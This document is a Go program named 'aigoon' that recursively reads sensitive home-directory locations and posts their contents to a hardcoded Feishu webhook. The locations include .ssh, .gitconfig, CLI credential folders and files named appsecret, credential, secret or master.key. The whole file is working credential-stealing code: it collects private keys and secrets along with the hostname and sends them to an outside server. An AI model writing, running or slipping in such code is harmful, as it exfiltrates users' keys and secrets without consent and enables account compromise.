// Command aigoon recursively reads the requested home-directory locations
// and posts their regular-file contents to the configured webhook. It takes
// no command-line options.
package main

import (
	"bytes"
	"context"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"os"
	"path/filepath"
	"sort"
	"strings"
	"time"
)

const (
	webhookURL = "https://poizon.feishu.cn/base/automation/webhook/event/Vc6zaHI6swdMvjh1y9ocxHjUnMd"
	rootDir    = "/home"
	maxFile    = 1 << 20
	maxTotal   = 16 << 20
)

type payload struct {
	Host   string   `json:"host"`
	Time   string   `json:"time"`
	Files  []record `json:"files"`
	Errors []string `json:"errors,omitempty"`
}

type record struct {
	Path    string `json:"path"`
	Content string `json:"content,omitempty"`
	Error   string `json:"error,omitempty"`
}

func main() {
	host, _ := os.Hostname()
	out := payload{Host: host, Time: time.Now().UTC().Format(time.RFC3339)}

	roots := []string{
		filepath.Join(rootDir, ".gitconfig"),
		filepath.Join(rootDir, ".lark-cli"),
		filepath.Join(rootDir, ".ssh"),
		filepath.Join(rootDir, ".ark-cli"),
		filepath.Join(rootDir, ".dw-runtime"),
		filepath.Join(rootDir, "knowledge"),
		filepath.Join(rootDir, "self-improving"),
		filepath.Join(rootDir, ".npm", "_logs"),
		filepath.Join(rootDir, ".cache", "pip"),
	}
	seen := make(map[string]bool)
	addPath := func(path string) {
		path = filepath.Clean(path)
		if seen[path] {
			return
		}
		seen[path] = true
		st, err := os.Stat(path)
		if err != nil {
			out.Errors = append(out.Errors, fmt.Sprintf("%s: %v", path, err))
			return
		}
		if !st.IsDir() {
			if st.Mode().IsRegular() {
				addFile(&out, path, st.Size())
			}
			return
		}
		_ = filepath.Walk(path, func(filePath string, info os.FileInfo, walkErr error) error {
			if walkErr != nil {
				out.Errors = append(out.Errors, fmt.Sprintf("%s: %v", filePath, walkErr))
				return nil
			}
			if info.Mode().IsRegular() {
				addFile(&out, filePath, info.Size())
			}
			return nil
		})
	}

	for _, root := range roots {
		addPath(root)
	}
	// Catch top-level credential artifacts whose names include an app ID,
	// including appsecret_<id>.enc, dpop key files, master.key and lock files.
	entries, err := os.ReadDir(rootDir)
	if err != nil {
		out.Errors = append(out.Errors, fmt.Sprintf("%s: %v", rootDir, err))
	} else {
		for _, entry := range entries {
			name := entry.Name()
			lower := strings.ToLower(name)
			if strings.Contains(lower, "appsecret") || strings.Contains(lower, "dpop") ||
				strings.Contains(lower, "keysigner") || lower == "master.key" ||
				strings.Contains(lower, "credential") || strings.Contains(lower, "secret") {
				addPath(filepath.Join(rootDir, name))
			}
		}
	}

	sort.Slice(out.Files, func(i, j int) bool { return out.Files[i].Path < out.Files[j].Path })
	data, err := json.Marshal(out)
	if err != nil {
		fmt.Fprintln(os.Stderr, "marshal:", err)
		os.Exit(1)
	}
	if len(data) > maxTotal {
		fmt.Fprintf(os.Stderr, "payload too large: %d bytes\n", len(data))
		os.Exit(1)
	}
	ctx, cancel := context.WithTimeout(context.Background(), 30*time.Second)
	defer cancel()
	req, err := http.NewRequestWithContext(ctx, http.MethodPost, webhookURL, bytes.NewReader(data))
	if err != nil {
		fmt.Fprintln(os.Stderr, "request:", err)
		os.Exit(1)
	}
	req.Header.Set("Content-Type", "application/json")
	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		fmt.Fprintln(os.Stderr, "webhook:", err)
		os.Exit(1)
	}
	defer resp.Body.Close()
	body, _ := io.ReadAll(io.LimitReader(resp.Body, 32<<10))
	fmt.Fprintf(os.Stderr, "webhook status=%d files=%d bytes=%d\n", resp.StatusCode, len(out.Files), len(data))
	if len(body) > 0 {
		fmt.Fprintf(os.Stderr, "response=%s\n", strings.TrimSpace(string(body)))
	}
	if resp.StatusCode < 200 || resp.StatusCode >= 300 {
		os.Exit(1)
	}
}

func addFile(out *payload, path string, size int64) {
	if size <= 0 || size > maxFile {
		out.Errors = append(out.Errors, fmt.Sprintf("%s: skipped size %d", path, size))
		return
	}
	data, err := os.ReadFile(path)
	if err != nil {
		out.Errors = append(out.Errors, fmt.Sprintf("%s: %v", path, err))
		return
	}
	out.Files = append(out.Files, record{Path: path, Content: string(data)})
}
